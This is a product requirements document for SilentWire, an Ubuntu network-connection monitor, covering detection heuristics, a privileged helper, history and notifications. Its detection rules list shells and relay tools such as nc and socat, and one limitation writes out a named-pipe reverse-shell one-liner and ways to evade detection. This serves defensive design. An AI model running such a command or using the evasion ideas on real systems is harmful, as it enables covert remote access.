# SilentWire — Product Requirements

## FR-001 — Active Network Connections

**Priority:** Must have

**Status:** Approved (2026-11-27, with owning UID and username clarification; scope, shared-socket and username clarifications 2026-11-27; known limitations extended after M1, M2 and M3, validation updated after M2, 2026-11-27; owner of kernel-held sockets shown as none, 2026-11-30, D93)

### User Story

As an Ubuntu user, I want to see active network connections on my computer so that I can understand which applications communicate with external systems.

### Scope

Monitoring covers the TCP and UDP sockets observable within the application's current
network namespace, subject to operating system permissions and snapshot timing.

- TCP and UDP sockets over IPv4 and IPv6.
- All socket states, including LISTEN and TIME_WAIT.
- Loopback addresses (`127.0.0.0/8`, `::1`) are included.
- Only sockets in the application's own network namespace (see Known Limitations).

### Acceptance Criteria

- The application displays active TCP connections.
- UDP socket information is displayed where available.
- Each connection displays its local IP address and port.
- Each connection displays its remote IP address and port when available.
- The protocol and connection state are displayed where applicable.
- The process name and PID are displayed when available.
- A socket can have zero, one or multiple observable owning processes. All observable
  owning processes are shown for the socket, and the socket is listed only once.
- Missing process information is explicitly marked as unknown.
- Each connection displays the UID of the user owning the socket.
- Each connection displays the username of the owning user when it can be resolved.
- If the username cannot be resolved locally, the numeric UID is displayed in its place.
- If the socket has no owner (kernel-held sockets such as TIME_WAIT), the owner is
  explicitly shown as none, with an explanation on hover (D93).
- The connection list refreshes automatically every 2 seconds (fixed interval).
- The user interface remains responsive during refreshes.
- The application runs without root privileges.

### Validation

Compare the displayed connections against the output of `ss`, accounting for
permissions and connection timing:

- **Socket list:** compare against `ss -tuna`. Differences must be explainable by
  sockets opening or closing between the two snapshots.
- **Process information:** compare against unprivileged `ss -tunap` (pass
  criterion), which is subject to the same permissions as the application: the
  process sets must match for every socket. A socket shared by several processes
  appears once with all observable processes, as in `ss -p`. Processes of other users
  and processes that restrict access to their file descriptors (for example
  `gnome-keyring-daemon`, `ssh-agent`) are shown as unknown. A comparison with
  `sudo ss -tunap` is optional and informational only, and requires separate approval
  because it is a privileged command.
- **Owner:** compare UIDs against `ss -tunae` (`uid:` field; `ss` omits `uid:0`) and
  usernames against `/etc/passwd`.

### Known Limitations

Snapshot-based monitoring may miss short-lived connections.

Process identification depends on operating system permissions and available information. Without elevated privileges, processes owned by other users and system services are shown as unknown.

Sockets inside other network namespaces (for example, Docker containers) are not displayed.

The socket tables are not read atomically: the four tables are read one after another, and within a table a socket may rarely be skipped or reported twice while sockets are created or closed during reading.

The network device a socket is bound to (shown by `ss` as `%lo`, for example) is not available from the kernel socket tables and is not displayed.

Address decoding relies on the kernel's native byte order and has been tested on x86_64 only.

Process names are the kernel's short process name (`comm`, at most 15 bytes). It may be truncated, and a process can set it itself, for example to imitate another program.

The listed processes are the observable holders of a socket, not necessarily all holders: processes of other users, protected processes, and descriptors being passed between processes are not shown.

Process information reflects the moment of the scan; a socket passed to another process, or a process that starts a different program, after the scan is shown correctly only at the next refresh.

Sockets are matched to processes by kernel inode number, which the kernel does not guarantee to be unique. In rare cases a connection could be attributed to an observable process that holds a different socket (for example a Unix socket) with the same number. `ss` has the same limitation.

The desktop application is tested in GNOME on X11 only. It has no screen-reader (accessibility) support in the MVP, and monitoring stops when the window is closed.

X11 does not isolate applications of a session: other applications can read the window contents, and with a remote display (for example `ssh -X`) the window contents are transmitted over the network.

The system's OpenGL driver (Mesa) looks up the current user through the system name service to locate its cache directory. On machines whose name service contacts a directory server from within the application (for example `libnss-ldap`), this could cause network traffic that SilentWire itself does not initiate (ADR-0006 note, D40).

Usernames are resolved from `/etc/passwd` only (ADR-0006). Accounts not defined there (for example systemd dynamic users or directory-service users) are shown by numeric UID.

---

## FR-002 — Connection Filtering

**Priority:** Must have

**Status:** Approved (2026-11-27, with changes 1–5 of the M3 review, D44)

### User Story

As an Ubuntu user, I want to filter the connection list so that I can focus on the connections relevant to my question.

### Acceptance Criteria

- The user can filter by protocol (TCP, UDP).
- The user can filter by IP version (IPv4, IPv6).
- The user can filter by connection state (e.g. ESTAB, LISTEN, TIME-WAIT).
- The user can hide or show loopback connections.
- The user can enter free text that matches process name, PID, user name, UID, local or remote address, and port.
- Free-text matching is case-insensitive and matches any part of a value (for example, `chrom` matches `chrome`).
- Multiple filters combine with AND logic.
- By default no connection is hidden, including loopback connections.
- Filters remain applied across automatic refreshes.
- The interface shows the number of displayed connections and the total number of connections.
- Filters can be cleared with a single action.
- Applying a filter does not wait for the next refresh.

### Out of Scope

- Saving filters between application restarts.
- Filtering by hostname or geographic location (no DNS or GeoIP in the MVP).
- A filter for flagged connections; it is specified in FR-003 (M5).
- Sorting by column; the table keeps its fixed order (D39).

---

## FR-003 — Basic Suspicious Activity Detection

**Priority:** Must have

**Status:** Approved (2026-11-27, with executable path collection and changes 2–7, D48; DET-004 limited to outgoing connections and known limitations added after M5, D50–D51). DET-006 to DET-009 added 2026-11-29, D69.

### User Story

As an Ubuntu user, I want potentially suspicious network activity to be highlighted with an explanation so that I can decide whether it needs my attention.

### General Acceptance Criteria

- Each flagged connection shows an indicator in the connection list, as text ("Warning" or "Info"), not as a symbol.
- Each finding shows the rule identifier, a severity (Info or Warning), and a plain-language explanation containing the concrete values that triggered it; explanations are shown on hover over the indicator.
- Findings are re-evaluated on every refresh and disappear when the condition no longer holds.
- Detection uses only locally available data. No external services or downloaded lists.
- Detection never blocks, terminates, or modifies traffic or processes.
- The interface uses neutral wording ("flagged for review"), not "malicious" or "safe".
- Rules that need process information use only observable processes (FR-001). A connection whose process is unknown is never flagged by such a rule.
- The user can filter the list to flagged connections only (extends FR-002).
- Names and paths shown in explanations are escaped like all other untrusted text.

### Data Collected for Detection

- For each observable process, the path of its executable (`/proc/<pid>/exe`), including whether the file was deleted. Like file descriptors, it is readable only for the current user's non-protected processes (unless Show all processes is active, FR-004); otherwise it is unknown and DET-001, DET-002, DET-008 and DET-009 do not apply.
- For each observable process, the identity (device and inode) of its running executable file (`stat` of `/proc/<pid>/exe`, same access rules), used by FR-005 (D66).
- For each socket held by an observable process, whether it is that process's descriptor 0, 1 or 2 (DET-006). Taken from the descriptor numbers the process scan already lists; no additional reads.

### Rules

| ID | Severity | Condition | Applies to | Example explanation |
|---|---|---|---|---|
| DET-001 | Warning | The process executable is located in `/tmp`, `/var/tmp` or `/dev/shm` (or below). | All sockets of that process | "Process `x` (PID 1234) runs from `/tmp/x`. Programs in temporary directories are a common sign of downloaded or dropped code." |
| DET-002 | Warning | The process executable was deleted from disk while still running (including programs running only from memory). | All sockets of that process | "Process `x` (PID 1234) is running from a file that no longer exists on disk (`/usr/bin/x (deleted)`)." |
| DET-003 | Info | A TCP socket listens on all interfaces (`0.0.0.0` or `::`), making it reachable from other machines on the network, subject to firewall rules. | That listening socket | "A program listens on port 8080 on all network interfaces." |
| DET-004 | Info | An established **outgoing** connection to a **public** remote address uses a remote port that is not in the common-ports list. A TCP connection whose local port is a listening port of this machine (same address or all interfaces) is incoming and is not checked. Not public: loopback, private (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `fc00::/7`), link-local (`169.254.0.0/16`, `fe80::/10`), shared (`100.64.0.0/10`), multicast, unspecified; IPv4-mapped addresses are judged as IPv4. | That connection | "Process `x` is connected to 203.0.113.5 on port 4444, which is not a commonly used service port." |
| DET-005 | Warning | A single process has established connections to more than 50 distinct remote IP addresses in one snapshot. | That process's established connections | "Process `x` (PID 1234) is connected to 74 different remote addresses." |
| DET-006 | Warning | A process has a network connection (TCP established, or UDP with a remote address) as its standard input, output or error (descriptor 0, 1 or 2). This is how reverse and bind shells work: the program reads commands from and writes results to the network. Local (UNIX) sockets do not count. | That connection | "Process `bash` (PID 4242) uses its network connection to 203.0.113.5:4444 as standard input and output. This is how remote shells work: commands are read from the network." |
| DET-007 | Warning | A shell or network relay tool has an established TCP connection to a non-loopback address, or a TCP socket listening on a non-loopback address. Matches if the process name or the file name of its executable is one of: `bash`, `sh`, `dash`, `zsh`, `ksh`, `mksh`, `fish`, `csh`, `tcsh`, `nc`, `netcat`, `nc.openbsd`, `nc.traditional`, `ncat`, `socat`. | That socket | "Process `nc` (PID 5150) listens on port 4444 on 0.0.0.0. Shells and relay tools such as netcat are rarely network programs; attackers use them for remote access." |
| DET-008 | Info | The process executable is inside a hidden directory (a path component starting with `.`) under a home directory (`/home/<user>/…` or `/root/…`), e.g. `~/.cache/x`. | All sockets of that process | "Process `x` (PID 1234) runs from `/home/ana/.cache/x`, a hidden directory in a home folder. Developer tools install there, but so does dropped code." |
| DET-009 | Warning | A process has the name of a known program (FR-005 list) but its executable path is none of that program's expected paths (the FR-005 "unexpected location" case, now also a finding). | All sockets of that process | "Process `sshd` (PID 4242) runs from `/tmp/x`, but `sshd` is expected at `/usr/sbin/sshd`. A familiar name on another file can be a disguise." |

Common-ports list (DET-004): 22, 53, 80, 443, 853, 993, 995, 465, 587, 123, 5353.

### Rules Considered and Not Proposed

- **Unknown process with an external connection:** without elevated privileges this would flag most system services, producing noise.
- **Known-bad IP or domain lists:** require external data (excluded by D8).
- **UDP sockets bound to all interfaces:** normal for services such as mDNS; excluded from DET-003 to avoid noise.
- **Interpreters (`python3`, `perl`, `node`, `ruby`) with network connections:** normal for package tools (`unattended-upgrade` and `pip` are Python) and editors (VS Code extensions run on `node`). Interpreter-based remote shells are still caught by DET-006 when they redirect their standard streams.

### Known Limitations

- The rules are simple heuristics. A connection without a flag is not necessarily safe, and software designed to avoid detection can do so (for example by running through an interpreter or the dynamic loader, from another user-writable directory, splitting connections across processes, or relaying through a local proxy).
- The process-based rules (DET-001, DET-002, DET-005 to DET-009) only see observable processes (the current user's non-protected processes, unless Show all processes is active, FR-004).
- DET-002 cannot distinguish a deleted file from a file whose name ends in " (deleted)", and it also fires for long-running programs whose file was replaced by a package upgrade.
- DET-003 does not know firewall rules; a flagged listener may still be blocked.
- DET-005 also counts connections accepted by a local server (incoming).
- The port list (DET-004) and the threshold (DET-005) are fixed.
- Findings are not stored; a short-lived connection's flag disappears with it.
- DET-006 only sees the process that holds the socket on a standard stream. A remote shell relayed through pipes or a named pipe (e.g. `mkfifo f; sh -i <f | nc host port >f`) puts the socket on `nc`'s other descriptors, so DET-006 does not fire; DET-007 catches it only if the relay keeps a listed name and the remote address is not loopback.
- DET-006 also fires for legitimate inetd-style services that receive a connection on their standard input (e.g. `xinetd`, systemd units with `StandardInput=socket` and `Accept=yes`); these are rare on a desktop.
- DET-007 matches by name: a renamed copy of a shell is not caught (unless DET-001/DET-008 apply), and developers' own use of `nc` or `socat` is flagged. A shell that inherited a socket from its parent is also flagged.
- DET-008 fires for software that legitimately installs under hidden home directories, e.g. `~/.cargo`, `~/.rustup`, `~/.nvm`, `~/.local/bin`, Steam and JetBrains tools. It does not know non-standard home directories outside `/home` and `/root`, and a hidden executable file in a visible directory (e.g. `~/.x`) is not flagged; only hidden directories count.
- DET-009 fires for legitimate alternative installations of a listed program (e.g. Firefox unpacked from a tarball into the home directory or a Flatpak build). Snap Docker and Thunderbird's `Socket Process` were added to the FR-005 list for this reason (D71). It compares path text only: a different file mounted at the expected path in another mount namespace is not flagged (the FR-005 hover shows it as a different file).

---

## FR-004 — Show All Processes on Request

**Priority:** Should have

**Status:** Approved (2026-11-28, D58)

### User Story

As an Ubuntu user, I want to see which process owns every connection, including those of other users and system services, when I explicitly ask for it, so that "unknown" does not hide what is using the network.

### Acceptance Criteria

- The window offers an action to show all processes. Nothing changes until the user chooses it.
- Choosing it asks for an administrator password through the system's standard prompt (polkit). Cancelling or failing leaves the window unchanged and says so.
- While active, process information (name, PID, executable path) is shown for connections of all users that the system can attribute, and the process-based detection rules (DET-001, DET-002, DET-005 to DET-009, wording updated after M9, D70) apply to them.
- The window shows clearly that administrator access is active, and the user can stop it at any time; closing the window stops it too.
- The graphical application itself never runs with elevated privileges; only a separate helper does, with the minimum rights needed, and only while active.
- The helper sends no data anywhere, writes no files and does not modify the system.
- If the helper stops unexpectedly, the window returns to unprivileged information and says so.

### Out of Scope

- Starting the helper automatically, at login, or keeping it after the window closes.
- Processes in other network namespaces (containers).
- Any action on processes or connections (still visibility only).

### Known Limitations

- Requires the installed package (the polkit policy refers to the installed path) and an administrator account.
- Closing connections (no process) and processes in other network namespaces stay without process.
- Stop and window close take effect after the current helper request, at most about 3.5 s.
- Any local user can make the helper's answer large or slow; the window then shows a shortened list with a warning, or ends the session with a message.

---

## FR-005 — Descriptions of Known Processes

**Priority:** Could have

**Status:** Approved (2026-11-28, D62, D63; list paths and known limitations extended after the M8 reviews, D64; verification by file identity, D65, D66)

### User Story

As an Ubuntu user, I want a short explanation of common system services and
applications, so that I can tell normal background activity from something worth
checking.

### Acceptance Criteria

- SilentWire contains a fixed, built-in list of common Ubuntu programs. Each entry has
  the process name, the expected executable path(s) and a plain-language description
  of one or two sentences (what the program does, what its typical ports mean).
- The hover text of the Process cell shows the description below the existing
  `PID <n>: <name>` line, for each listed process of the connection.
- A description is shown as verified only when the process name and the
  executable path match the entry and the running file is the very file found at
  that path on this system (same device and inode, D66).
- When name and path match but the running file is a different file (for example
  inside a container, or a file mounted over the path in another mount namespace),
  the description is shown marked "not verified: it runs a different file than the
  one at this path on this system" (D66).
- When the name matches but the executable path or file is unknown (another user's
  or a protected process without Show all processes, FR-004), the description is
  shown marked "identified by name only, not verified".
- When the name matches but the executable path differs, no description is shown;
  the hover text says instead that the program runs from an unexpected location,
  naming the actual and the expected path(s).
- When the path matches but the file was deleted or replaced while running, the
  description is shown marked not verified, with a note that the program was
  updated or removed while running (D66).
- Unlisted processes keep their current hover text.
- The list is part of the program: no network access, no user-editable
  configuration. Besides what FR-001/FR-003 collect, SilentWire reads only the
  identity (`stat`, metadata only) of an expected file whose path a running
  process matches, at most once per path and refresh (D66).

### Out of Scope

- A detection rule for name/path mismatches (would change FR-003; may be proposed
  separately, D62). Added as FR-003 DET-009 (D69).
- Descriptions for ports or remote addresses without a known process.
- User-defined descriptions or online lookups (D8).
- Programs run by an interpreter (Python, Java, shell scripts): their executable is
  the interpreter, so they cannot be verified by path.

### Known Limitations

- The list covers common programs of a stock Ubuntu desktop and a few widely used
  applications; anything else has no description.
- A verified match means only "this name runs the file installed at the expected
  path". It does not prove that file itself is genuine or unmodified.
- Legitimate alternative installations (for example a program built into
  `/usr/local`) are reported as an unexpected location.
- Process names are at most 15 characters (kernel limit); the list uses the
  shortened names.
- A verified match covers only the program file's location, not its configuration,
  arguments or the user it runs as (for example, a user can start `/usr/sbin/sshd`
  with their own configuration on another port).
- Expected paths were checked on the reference machine (Ubuntu 20.04, Docker from
  Ubuntu's `docker.io` package) and from package layouts of later releases; other
  installations (e.g. the Docker snap) are reported as an unexpected location.
- `/opt/google/…` is only as trustworthy as the permissions of `/opt`.
- The hover text shows at most 5 distinct descriptions or warnings per connection:
  unexpected locations, then different or replaced files (from all processes of the
  connection), then descriptions of the listed processes; the rest is counted.
- The identity of a running file is read only when its path is an expected path
  (root-owned local directories), so a program on a hung network or FUSE mount
  cannot stall the scan. Systems with `/usr` on a network file system are not
  covered by this protection.
- One refresh is one moment: during a package upgrade a program can show "different
  file" for one refresh before it shows "replaced". A program that replaces itself
  (exec) between the reads is shown unverified for that refresh.
- Electron applications such as `code` can run arbitrary scripts with their own,
  verified executable (`ELECTRON_RUN_AS_NODE`); verification covers the program file
  only.
- When the expected file cannot be read on this system (e.g. a snap revision that
  was removed while the program runs), the description is marked "could not be read
  for comparison".

---

## FR-006 — Local History and First-Seen Detection

**Priority:** Should have

**Status:** Approved (2026-11-29, D73; learning and finding window 10 minutes, D75)

### User Story

As an Ubuntu user, I want SilentWire to remember what normally uses the network on my
computer and to keep a record of flagged activity, so that I am told when something
new appears and can review flags I missed while not looking at the window.

### Acceptance Criteria — Storage

- History is kept in one local SQLite file, `$XDG_DATA_HOME/silentwire/history.sqlite3`
  (default `~/.local/share/silentwire/history.sqlite3`). The directory is created with
  mode 0700 and the file with mode 0600. Nothing is transmitted anywhere. The
  privileged helper (FR-004) never reads or writes it.
- Exactly this is stored, nothing else:
  - **Baseline:** for each known activity, the program key (see below), the kind of
    activity (outgoing connection, or TCP listener with port and scope), and the times
    it was first and last seen.
  - **Event log:** for each finding, the times it was first and last seen, its rule,
    severity and explanation. Explanations contain process names, PIDs, paths,
    addresses and ports exactly as the window showed them.
  - Not stored: connection lists, snapshots, or anything about connections that were
    not flagged.
- **Retention:** events older than 30 days are deleted, and at most 10,000 events are
  kept (oldest deleted first). Baseline entries not seen for 90 days are deleted.
  Retention runs at start and then every hour; the 10,000 limit is also applied
  whenever events are added.
- **Limits (D76):** at most 20,000 baseline entries (when full, new activity is still
  flagged but no longer remembered, and the window says so) and at most 200 new
  events per snapshot.
- The user can clear all history (events and baseline) from the window after a
  confirmation. Deleted data is overwritten in the file (`secure_delete`), the file is
  compacted, and learning starts again.
- Starting SilentWire with `--no-history` disables history for that run: no file is
  created, opened or written, and DET-010/DET-011 do not apply.
- If the history cannot be opened or written (permissions, disk full, damaged file,
  newer schema, locked by another instance), monitoring and detection continue
  without it. The window says that history is unavailable and why. SilentWire never
  deletes or replaces the file on its own.

### Acceptance Criteria — Event Log

- A finding of any rule is recorded once when it appears. While it stays, its
  last-seen time is updated. If it disappears and appears again, that is a new event.
  A finding is identified by its rule and explanation text; for DET-005 the address
  count is left out (rule and process), so a changing count continues the same event,
  which keeps the explanation of when it was first seen (D85).
- The window has a History view: newest first, with columns First seen, Last seen,
  Severity, Rule and Explanation (escaped like all other untrusted text). It shows the
  newest 1,000 events.

### Acceptance Criteria — First-Seen Rules

- **Program key:** the executable path of an observable process, with ` (deleted)`
  removed and a snap revision segment replaced (`/snap/<name>/<revision>/…` becomes
  `/snap/<name>/*/…`) so that snap updates are not "new". A process whose executable
  path is unknown has no program key.
- **Learning:** when the history is created or cleared, the first 10 minutes of
  monitoring (time with SilentWire running) only build the baseline. DET-010 and
  DET-011 do not fire during learning. The window shows that learning is in progress
  and the minutes left.
- A first-seen finding stays on its socket while the socket exists, for at most 10
  minutes after the activity was first seen. After that the activity is simply part
  of the baseline.

| ID | Severity | Condition | Applies to | Example explanation |
|---|---|---|---|---|
| DET-010 | Info | After learning, an observable process with a program key has an established **outgoing** TCP connection (as in DET-004) to a non-loopback address, and that program key has never had one before. | That program's outgoing connections | "Program `/opt/x/x` (process `x`, PID 1234) is using the network for the first time since history started on 2026-11-29." |
| DET-011 | Info | After learning, a TCP socket listens on a non-loopback address (all interfaces or a specific one), and this combination of listener, port and scope has never been seen before. The listener is the program key, or, if the process is not observable or its executable path is unknown, the owning user (e.g. "an unknown program of user `root`"). | That listening socket | "Program `/usr/bin/python3.8` (process `python3`, PID 4321) listens on port 8000 on all interfaces for the first time since history started on 2026-11-29." |

### Out of Scope

- Remembering remote addresses or remote ports per program (a destination history).
- Allow or deny lists edited by the user, export of the history, statistics.
- Notifications and background monitoring (background mode not planned, D84; notifications are FR-007, D78): history grows only while the window
  is open.
- Encryption of the history file.

### Known Limitations

- History and first-seen detection work only while SilentWire runs. Snapshot polling
  misses connections shorter than the refresh interval (FR-001).
- Anything that runs during learning becomes part of the baseline, including
  unwanted software already present.
- The program key is a path. All scripts run by one interpreter (`python3`, `node`,
  `bash`) share one key. A program installed at a new path counts as new; a different
  file at a known path does not.
- Anyone using the same user account can read, change or delete the history; it is
  not tamper-proof.
- The event log stores addresses that appeared in explanations (DET-004, DET-006,
  DET-007): this is a partial record of past connections, kept for up to 30 days.
- Changing the system clock affects retention and learning times.
- A finding that is still present when SilentWire starts again is recorded as a new
  event (one per session).
- Programs running as the same user can change the history, for example to make a
  program count as already known so that DET-010/DET-011 never fire for it.
- "Clear history" overwrites the content inside the history file and its write-ahead
  log. Copies the file system keeps elsewhere (SSD wear levelling, journals,
  snapshots, backups) are outside SilentWire's control.
- Another local user can open many listeners to fill the baseline (D76); new activity
  is then flagged but no longer remembered.

---

## FR-007 — Desktop Notifications

**Priority:** Should have

**Status:** Approved (2026-11-29, D78; limits and retry refined after the M11 reviews, D79; DET-005 identity without the count, D85)

### User Story

As an Ubuntu user, I want SilentWire to tell me when something important appears,
so that I do not have to watch the window to notice a remote shell or a new program
on the network.

### Acceptance Criteria

- While SilentWire runs (its window may be minimized or covered by other windows), a
  desktop notification is shown when a **notifiable finding** appears:
  - any finding with severity **Warning** (DET-001, DET-002, DET-005, DET-006,
    DET-007, DET-009);
  - a **first-seen** finding (DET-010, DET-011).
  Other Info findings (DET-003, DET-004) are not notified; they stay in the window
  and the History view.
- Findings already present in the first snapshot after start are not notified (they
  are visible in the window). A finding is notified again only if it reappears more
  than one hour after its last notification. A finding is identified as in the event
  log (FR-006): by its rule and explanation, for DET-005 without the address count
  (D85), so a changing count is not a new finding.
- **Content:** title "SilentWire: Warning" or "SilentWire: new network activity"
  (first-seen), body "<rule>: <explanation>". Text from the system is cleaned for the
  notification (control and invisible characters removed, notification markup
  characters escaped) and the body is cut to 300 characters.
- **Grouping and limits:** new notifiable findings of one snapshot are combined into
  one notification ("3 new findings", Warnings first, then by rule, then in order of
  appearance). At most one notification per 10 seconds; at most 20 per rolling hour,
  of which at most 10 may contain only first-seen findings (D79), so that a flood of
  new listeners cannot silence Warnings. Warnings that do not fit are held and
  notified when there is room; first-seen findings that do not fit are left out. At
  most one notification per hour says that findings were left out and can be seen in
  the window and History.
- The window also requests attention (taskbar or dock highlight) when it is not
  focused and a notification is sent.
- The user can turn notifications off for the current run with a checkbox in the
  window, or for a whole run with `--no-notifications`. The window shows whether
  notifications are on, off, or unavailable.
- If notifications cannot be sent, monitoring continues and the window says
  notifications are unavailable: for the whole run if the notification tool is
  missing, otherwise for 1, 5, then 30 minutes after each failure, after which they
  are tried again (D79).
- Notifications use the desktop's standard notification service through the
  `notify-send` program (ADR-0009). Nothing is sent over the network.

### Out of Scope

- Keeping SilentWire running after its window is closed, a tray icon and autostart
  (not planned, D84).
- Clicking a notification to open the window or a specific connection (the Ubuntu
  20.04 notification tool cannot report clicks).
- Sounds, user-chosen rules per finding, and saving the on/off choice between runs.

### Known Limitations

- Notifications appear only while SilentWire runs; closing the window stops them.
- GNOME shows notifications on the lock screen by default, including their text
  (process names, paths, addresses). This can be turned off in the system settings
  (Notifications → Lock Screen Notifications).
- During "Do Not Disturb", GNOME keeps notifications in the message list without
  showing them.
- Findings shorter than the refresh interval are missed, as everywhere (FR-001).
- Notification texts also stay in the desktop's message list until dismissed;
  other notification daemons (e.g. on other desktops) may keep a history on disk.
- A long path in an explanation can use most of the 300 characters; the full text is
  in the window and History.
- A local user who creates findings quickly can use up the budget for first-seen
  notifications (10 per hour); Warnings keep their own room.

---

## FR-008 — Start at Login

**Priority:** Should have

**Status:** Approved (2026-11-29, D81; refined after the M12 reviews, D82)

### User Story

As an Ubuntu user, I want SilentWire to start by itself when I log in, minimized, so
that monitoring, history and notifications are active without me remembering to open
it.

### Acceptance Criteria

- The window has a **Start at login** checkbox, off by default. SilentWire never turns
  it on by itself.
- Turning it on writes one file, `$XDG_CONFIG_HOME/autostart/silentwire.desktop`
  (default `~/.config/autostart/silentwire.desktop`), the standard XDG autostart
  entry that GNOME reads at login. Its content is fixed:
  `Exec=/usr/bin/silentwire --minimized`, `TryExec=/usr/bin/silentwire` (absolute, so
  no other program called `silentwire` is started, and nothing happens if SilentWire
  is uninstalled), name, icon, and a marker line identifying it as written by
  SilentWire. The file is private to the user (0600). Turning it off deletes that
  file.
- The checkbox shows the actual state of the file on every start. A file at that path
  without SilentWire's marker (written by the user or another tool) is never changed
  or deleted; the window says so and the checkbox is disabled.
- Links at the file or folder path are refused, and so is a folder other users can
  write to. A new entry never replaces a file that appeared meanwhile; the file is
  written completely or not at all (written to a temporary file, then published).
- `silentwire --minimized` starts with the window minimized (taskbar only).
  Everything else works as usual: monitoring, history and notifications.
- The checkbox is available only in the installed package (`/usr/bin/silentwire`
  exists), because the entry starts the installed program; otherwise it is disabled
  with an explanation.
- If the file cannot be written or deleted, nothing else is affected, the window shows
  why, and the checkbox keeps showing the file's actual state and can be used again.

### Out of Scope

- Keeping SilentWire running after its window is closed, a tray icon (not planned, D84).
- System-wide autostart for all users, systemd user services.

### Known Limitations

- Closing the window stops SilentWire until the next login or manual start.
- The window may appear for a moment at login before it is minimized.
- Removing the package does not delete the autostart file (it is in the user's home);
  because of `TryExec`, GNOME then simply skips it. Turning the option off before
  uninstalling removes it.
- Other desktops than GNOME on X11 are not tested (D18).

---

## Non-Functional Requirements — Performance and Privacy

**Status:** Approved (2026-11-27); NFR-003, NFR-004 revised and NFR-007 added after M3
measurements (2026-11-27, D41)

**MVP target** values are acceptance criteria. **Optimization goals** are directions for
later improvement; they do not decide whether a milestone is accepted.

### Measurement Conditions

These conditions apply to every NFR below (details in `docs/DEVELOPMENT.md` §4):

- Release build on the reference machine (i7-8565U, 15 GiB, Ubuntu 20.04, kernel 5.4,
  GNOME on X11), on mains power.
- Each measurement runs 3 times; the **worst** run is reported and must pass.
- Each report records the commit hash, `uptime` load, the CPU frequency governor and,
  from M2 on, the total number of open file descriptors of the current user's
  readable processes (process attribution cost scales with it).
- "Added sockets" means sockets created by `scripts/socket-load.py --count N` in addition
  to the machine's normal sockets. The script creates N loopback TCP sockets in total and
  prints the number actually created.
- A missed target is reported with its measurements; targets are not changed without
  Product Owner approval.

| ID | Requirement | Acceptance criterion | Validation method | Measured in |
|---|---|---|---|---|
| NFR-001 | A snapshot is fast at typical scale. | With 1,000 added sockets, over 30 consecutive snapshots after one warm-up snapshot: median ≤ 20 ms and 95th percentile ≤ 50 ms. | `socket-load.py --count 1000 &` then `silentwire-probe --bench 30`, which prints minimum, median, 95th percentile, maximum and the cold first run. | M1 (sockets and owners), M2 (with processes) |
| NFR-002 | A snapshot stays well within the refresh interval at high scale. | With 10,000 added sockets: 95th percentile ≤ 250 ms over 30 snapshots. | As NFR-001 with `--count 10000`. | M1, M2 |
| NFR-003 | Bounded CPU usage while monitoring with the window visible. SilentWire is never idle: it collects sockets, scans processes and refreshes every 2 seconds. | MVP target: average CPU ≤ 10% of one logical CPU over 300 s, with 500 added sockets, window open and visible, no user input. Optimization goal: ≤ 5%. | Start the application, wait 30 s, then `scripts/measure-process.sh <pid> 300` (CPU time from `/proc/<pid>/stat` divided by elapsed time). | M3 |
| NFR-004 | Bounded memory of the desktop application. | MVP target: peak resident memory (`VmHWM`) ≤ 150 MB after 300 s with 1,000 added sockets. Optimization goal: ≤ 100 MB. | Same script (`VmHWM` from `/proc/<pid>/status`). | M3 |
| NFR-005 | The UI stays responsive during refreshes. | With 5,000 added sockets, window maximised on the 1920×1080 display, over 60 consecutive refreshes: for frames rendered within 500 ms after a new snapshot is applied, MVP target: no frame longer than 100 ms. Optimization goal: no frame longer than 50 ms. (The 95th percentile is reported for information.) | The application measures CPU time per frame (UI and rendering, as reported by eframe) when started with `SILENTWIRE_FRAME_STATS=1` and prints statistics after every 60 refreshes (the first refresh is excluded as warm-up). GPU time is not included. | M3 |
| NFR-006 | SilentWire creates no network sockets. | Zero `socket()` calls with domain `AF_INET` or `AF_INET6` during the whole run. Local sockets (`AF_UNIX`, e.g. X11) are permitted. | `strace -f -e trace=socket,connect,sendto,sendmsg <command> 2>&1 \| grep -E 'AF_INET6?'` prints nothing. Probe: `silentwire-probe --bench 30`. Desktop application: a 300 s run, plus `ss -tunap \| grep silentwire` prints nothing. | M1 (probe), M3 (desktop application) |
| NFR-007 | Bounded CPU usage while monitoring in the background (not applicable: background mode is not planned, D84). | MVP target: average CPU ≤ 5% of one logical CPU while monitoring without a visible window. Optimization goal: ≤ 2%. | Defined when background mode is planned. | When background mode is implemented |
